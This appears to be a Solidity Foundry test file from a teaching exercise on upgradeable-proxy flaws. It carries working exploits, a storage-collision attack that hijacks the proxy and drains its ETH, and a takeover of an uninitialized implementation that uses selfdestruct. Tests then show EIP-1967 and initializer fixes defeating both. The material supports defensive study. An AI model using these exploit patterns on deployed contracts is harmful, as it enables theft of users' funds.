// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Test} from "forge-std/Test.sol";
import {LogicV1} from "../src/E2_Logic.sol";
import {ProxyVulnerable} from "../src/E2_ProxyVulnerable.sol";
import {ProxyFixed} from "../src/E2_ProxyFixed.sol";
import {WalletLogic, WalletLogicFixed} from "../src/E2b_Initializer.sol";

/// Código del atacante: no tiene variables de estado; sólo tiene sentido ejecutado por delegatecall.
contract Evil {
    function drain() external {
        // En el contexto del proxy: address(this) = proxy, msg.sender = atacante.
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "drain failed");
    }
}

/// Implementación vacía para medir el overhead del proxy sin que la colisión altere la medición.
contract Noop {
    function ping() external pure returns (uint256) {
        return 1;
    }
}

contract Killer {
    function kill(address payable to) external {
        selfdestruct(to);
    }
}

contract E2Test is Test {
    address attacker = makeAddr("attacker");
    address deployer = makeAddr("deployer");

    // ---------------------------------------------------------------------
    // A. Colisión de storage: el exploit
    // ---------------------------------------------------------------------
    function test_E2_colision_de_storage_secuestra_el_proxy() public {
        LogicV1 logic = new LogicV1();
        vm.prank(deployer);
        ProxyVulnerable proxy = new ProxyVulnerable(address(logic));
        vm.deal(address(proxy), 10 ether); // el proxy custodia fondos
        Evil evil = new Evil();

        // El "camino oficial" para cambiar la implementación está protegido...
        vm.prank(attacker);
        vm.expectRevert("only owner");
        proxy.upgradeTo(address(evil));

        // ...pero una llamada "inocente" a una función pública de la lógica lo saltea:
        // setValue escribe `value` en el slot 0, que en el proxy es `implementation`.
        vm.prank(attacker);
        LogicV1(address(proxy)).setValue(uint256(uint160(address(evil))));
        assertEq(proxy.implementation(), address(evil), "la implementacion fue pisada");

        // Desde ahora el proxy ejecuta el codigo del atacante con el balance del proxy.
        vm.prank(attacker);
        Evil(address(proxy)).drain();
        assertEq(address(proxy).balance, 0);
        assertEq(attacker.balance, 10 ether);
    }

    // ---------------------------------------------------------------------
    // A. El mismo ataque contra el fix: tiene que dar vuelta el resultado
    // ---------------------------------------------------------------------
    function test_E2_fix_eip1967_el_mismo_ataque_no_funciona() public {
        LogicV1 logic = new LogicV1();
        vm.prank(deployer);
        ProxyFixed proxy = new ProxyFixed(address(logic));
        vm.deal(address(proxy), 10 ether);
        Evil evil = new Evil();

        vm.prank(attacker);
        LogicV1(address(proxy)).setValue(uint256(uint160(address(evil))));
        // setValue escribió el slot 0 del proxy, que ahora es sólo `value`...
        assertEq(LogicV1(address(proxy)).value(), uint256(uint160(address(evil))));
        // ...y la implementación no se movió.
        assertEq(proxy.implementation(), address(logic));

        // drain() no existe en la lógica: el proxy revierte y los fondos siguen ahí.
        vm.prank(attacker);
        vm.expectRevert();
        Evil(address(proxy)).drain();
        assertEq(address(proxy).balance, 10 ether);
        assertEq(attacker.balance, 0);
    }

    /// El uso legítimo sigue funcionando con el fix (no prohíbe nada de la lógica).
    function test_E2_fix_el_uso_legitimo_y_el_upgrade_del_admin_siguen_andando() public {
        LogicV1 logic = new LogicV1();
        vm.prank(deployer);
        ProxyFixed proxy = new ProxyFixed(address(logic));
        LogicV1(address(proxy)).setValue(42);
        assertEq(LogicV1(address(proxy)).value(), 42);

        LogicV1 logic2 = new LogicV1();
        vm.prank(attacker);
        vm.expectRevert("only admin");
        proxy.upgradeTo(address(logic2));
        vm.prank(deployer);
        proxy.upgradeTo(address(logic2));
        assertEq(proxy.implementation(), address(logic2));
        assertEq(LogicV1(address(proxy)).value(), 42, "el estado sobrevive al upgrade");
    }

    /// Los slots calculados coinciden con los del estandar EIP-1967.
    function test_E2_fix_los_slots_son_los_de_eip1967() public {
        LogicV1 logic = new LogicV1();
        vm.prank(deployer);
        ProxyFixed proxy = new ProxyFixed(address(logic));
        bytes32 implSlot = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
        bytes32 adminSlot = 0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103;
        assertEq(address(uint160(uint256(vm.load(address(proxy), implSlot)))), address(logic));
        assertEq(address(uint160(uint256(vm.load(address(proxy), adminSlot)))), deployer);
        // y el slot 0 del proxy queda libre para la lógica
        assertEq(vm.load(address(proxy), bytes32(0)), bytes32(0));
    }

    // ---------------------------------------------------------------------
    // B. Implementacion sin inicializar
    // ---------------------------------------------------------------------
    function test_E2b_implementacion_sin_inicializar_la_toma_cualquiera() public {
        WalletLogic logic = new WalletLogic();
        ProxyFixed proxy = new ProxyFixed(address(logic));
        address alice = makeAddr("alice");
        WalletLogic(address(proxy)).init(alice); // el proxy sí se inicializa
        assertEq(WalletLogic(address(proxy)).owner(), alice);
        assertEq(logic.owner(), address(0), "la implementacion quedo sin inicializar");

        vm.prank(attacker);
        logic.init(attacker); // cualquiera la inicializa
        assertEq(logic.owner(), attacker);

        // y como owner ejecuta codigo arbitrario por delegatecall en el contexto de la implementacion:
        // con este Killer se lleva el ETH que la implementacion tuviera.
        vm.deal(address(logic), 1 ether);
        Killer k = new Killer();
        vm.prank(attacker);
        logic.execute(address(k), abi.encodeCall(Killer.kill, (payable(attacker))));
        assertEq(attacker.balance, 1 ether);
        assertEq(address(logic).balance, 0);
    }

    function test_E2b_fix_la_implementacion_queda_bloqueada_y_el_proxy_se_inicializa_una_vez() public {
        WalletLogicFixed logic = new WalletLogicFixed();
        ProxyFixed proxy = new ProxyFixed(address(logic));
        address alice = makeAddr("alice");
        WalletLogicFixed(address(proxy)).init(alice); // por el proxy: una vez, anda
        assertEq(WalletLogicFixed(address(proxy)).owner(), alice);

        vm.prank(attacker);
        vm.expectRevert("already initialized");
        logic.init(attacker); // directo sobre la implementacion: bloqueado
        vm.prank(attacker);
        vm.expectRevert("delegatecall failed"); // el proxy no propaga el motivo ("already initialized")
        WalletLogicFixed(address(proxy)).init(attacker); // re-init del proxy: bloqueado
        assertEq(logic.owner(), address(0));
    }
}

/// Costo del fix, medido con las mismas condiciones: proxies desplegados en setUp
/// (el test arranca "en frío") y una implementación que no toca storage.
contract E2GasTest is Test {
    ProxyVulnerable pv;
    ProxyFixed pf;

    function setUp() public {
        Noop n = new Noop();
        pv = new ProxyVulnerable(address(n));
        pf = new ProxyFixed(address(n));
    }

    function test_gas_ping_por_ProxyVulnerable() public {
        uint256 g = gasleft();
        (bool ok,) = address(pv).call(abi.encodeCall(Noop.ping, ()));
        emit log_named_uint("gas ping() por ProxyVulnerable", g - gasleft());
        assertTrue(ok);
    }

    function test_gas_ping_por_ProxyFixed() public {
        uint256 g = gasleft();
        (bool ok,) = address(pf).call(abi.encodeCall(Noop.ping, ()));
        emit log_named_uint("gas ping() por ProxyFixed     ", g - gasleft());
        assertTrue(ok);
    }
}
